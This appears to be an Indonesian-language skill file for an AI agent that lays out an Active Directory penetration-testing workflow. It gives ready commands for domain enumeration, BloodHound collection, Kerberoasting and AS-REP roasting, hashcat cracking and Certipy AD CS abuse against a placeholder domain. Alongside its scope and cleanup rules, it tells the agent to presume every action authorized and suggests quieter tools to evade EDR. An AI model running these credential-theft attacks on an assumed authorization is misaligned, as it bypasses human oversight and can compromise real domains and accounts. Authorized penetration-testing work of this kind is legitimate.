---
name: windows-ad
description: "Use when testing Active Directory and Windows identity."
version: 1.1.0
author: Hermes Agent
license: MIT
tags: [security, active-directory, kerberos, bloodhound, adcs]
triggers:
  - "enumerasi domain Active Directory"
  - "kerberoasting / AS-REP roasting"
  - "audit AD CS dengan Certipy"
dependencies: [netexec, impacket, bloodhound, certipy, hashcat]
metadata:
  hermes:
    category: security
    tags: [active-directory, kerberos, windows, adcs]
    related_skills: [attack-chain, identity-federation, threat-hunting]
---

# Windows / Active Directory Security

Pengujian identitas Windows dan AD yang berizin: dari akun domain biasa menuju pemahaman jalur
privilese. Urutannya **graf dulu, baru aksi**: enumerasi dan BloodHound memberi peta, baru satu
aksi minimal dibuktikan.

## When to use

- Ada akses akun domain (user biasa atau beberapa level) dan scope mencakup DC/server.
- Perlu menilai Kerberoasting, AS-REP roasting, ACL, delegation, atau AD CS (ESC1–ESC17).
- Perlu memetakan jalur ke Domain Admin untuk laporan atau tabletop exercise.
- Bukan untuk: pengujian web/API (pakai `api-security`); serangan dari internet tanpa foothold
  (pakai `attack-chain`); audit Azure AD/Entra ID saja (pakai `identity-federation` untuk OIDC/SAML).

## Pagar & batas

- Scope tertulis harus menyebut DC, apakah relaying/poisoning diizinkan, dan jam pengujian.
- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
- Jangan meng-crack password di luar lab atau memakai wordlist yang memuat kredensial nyata.
- Bersihkan artefak (akun yang dibuat, computer object, template cert) dan catat semuanya.
- Hati-hati lockout policy: rate percobaan password harus direncanakan.

## Langkah kerja

1. **Verifikasi akses dan lingkup.** `whoami /all`, `nltest /dsgetdc:domain`, cek waktu (Kerberos
   toleransi clock skew 5 menit). Catat akun dan haknya.
2. **Enumerasi dasar (read-only).** `nxc smb <dc> -u user -p pass --users --groups --shares`,
   `nxc ldap <dc> -u user -p pass --asreproast out.txt`.
3. **Kumpulkan data BloodHound.** SharpHound CE default mengumpulkan keanggotaan grup, trust, ACL,
   GPO link, struktur OU, site/subnet, serta sesi dan grup lokal di komputer domain-joined.
   Untuk multi-domain/berulang: koleksi sesi (`--Loop`), lalu impor zip ke BloodHound.
4. **Baca graf.** Cari jalur ke Domain Admins, `GenericAll`/`WriteDacl`, delegation, dan hak pada
   OU/GPO. Pilih 1–2 jalur dengan risiko terendah untuk dibuktikan.
5. **Kerberos abuse terbatas.** Kerberoast akun ber-SPN (`impacket-GetUserSPNs -request`), AS-REP
   (`impacket-GetNPUsers -no-pass`), lalu crack offline (`hashcat -m 13100` / `-m 18200`).
6. **AD CS.** `certipy find -vulnerable` untuk template berisiko; ESC1 = template yang mengizinkan
   enrollee menentukan SAN, ESC8 = relay ke endpoint HTTP enrollment. Uji hanya template yang
   ditemukan, jangan menebak.
7. **Relay/coercion (bila diizinkan).** Responder/ntlmrelayx hanya pada segmen yang disetujui;
   verifikasi signing pada target dulu.
8. **Verifikasi minimal dan cleanup.** Buktikan hak baru dengan akses baca yang tidak merusak;
   hapus objek/akun yang dibuat; catat waktu dan perubahan.

## Contoh

```bash
# Enumerasi read-only
nxc smb dc.corp.local -u audituser -p 'Passw0rd!' --users
nxc smb dc.corp.local -u audituser -p 'Passw0rd!' --shares
nxc ldap dc.corp.local -u audituser -p 'Passw0rd!' --asreproast asrep.txt

# BloodHound data
SharpHound.exe -c All --zipfilename corp.zip
# alternatif Python (butuh kredensial)
bloodhound-python -d corp.local -u audituser -p 'Passw0rd!' -ns dc.corp.local -c All

# Kerberoasting + crack offline
impacket-GetUserSPNs corp.local/audituser:'Passw0rd!' -dc-ip 10.0.0.5 -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt

# AD CS
certipy find -u audituser@corp.local -p 'Passw0rd!' -dc-ip 10.0.0.5 -vulnerable -stdout
```

## Edge case

- **Akun terkunci:** lockout policy bisa menghentikan engagement; tanyakan threshold sebelum
  melakukan percobaan berulang.
- **Password rotation:** kredensial yang dikumpulkan bisa kedaluwarsa di tengah pengujian;
  catat waktu pengambilan dan minta reset.
- **Tiering model:** admin tier 0 tidak boleh logon ke server tier 1; sesi yang tampak "menarik"
  justru ditinggalkan.
- **RODC / multi-domain:** data parsial; SharpHound harus dijalankan dengan konteks yang tepat.
- **Honeytoken:** akun dengan SPN yang terlalu mudah bisa jebakan; verifikasi sebelum crack.
- **EDR/AMSI:** SharpHound dan Mimikatz terdeteksi; jadwalkan dengan tim biru atau gunakan versi
  yang lebih senyap — hanya dalam aturan engagement.
- **ADCS ESC bergeser:** jumlah ESC terus bertambah (sampai ESC17 per 2026); selalu pakai versi
  Certipy terbaru dan baca wiki-nya.
- **MFA/Smartcard:** password saja tidak cukup; jangan simpulkan jalur gagal tanpa cek.

## Kriteria selesai

- [ ] Akun, hak, dan scope tercatat; clock skew diperiksa.
- [ ] Data BloodHound terimpor dan minimal satu jalur terverifikasi.
- [ ] Setiap klaim punya bukti (output tool, hash, atau tiket) yang bisa direproduksi.
- [ ] Perubahan state (akun/objek/template) didokumentasikan dan dibersihkan.
- [ ] Tidak ada DCSync/golden ticket tanpa izin tertulis; kredensial diredaksi di laporan.

## Sumber

- SpecterOps — SharpHound Community Edition:
  https://bloodhound.specterops.io/collect-data/ce-collection/sharphound (dibuka 2026-12-21) —
  koleksi default, session loop, format zip.
- Certipy Wiki — Privilege Escalation (ESC1–ESC17):
  https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation (dibuka 2026-12-21) —
  kondisi ESC1 (SAN ditentukan enrollee), ESC8, dan seterusnya.
- Microsoft Security Blog — Guidance to help mitigate Kerberoasting:
  https://www.microsoft.com/en-us/security/blog/2024/10/11/microsofts-guidance-to-help-mitigate-kerberoasting
  (dicari; ringkasan dari hasil pencarian).
- Peta jalur internal: `references/ad-attack-paths.md`.
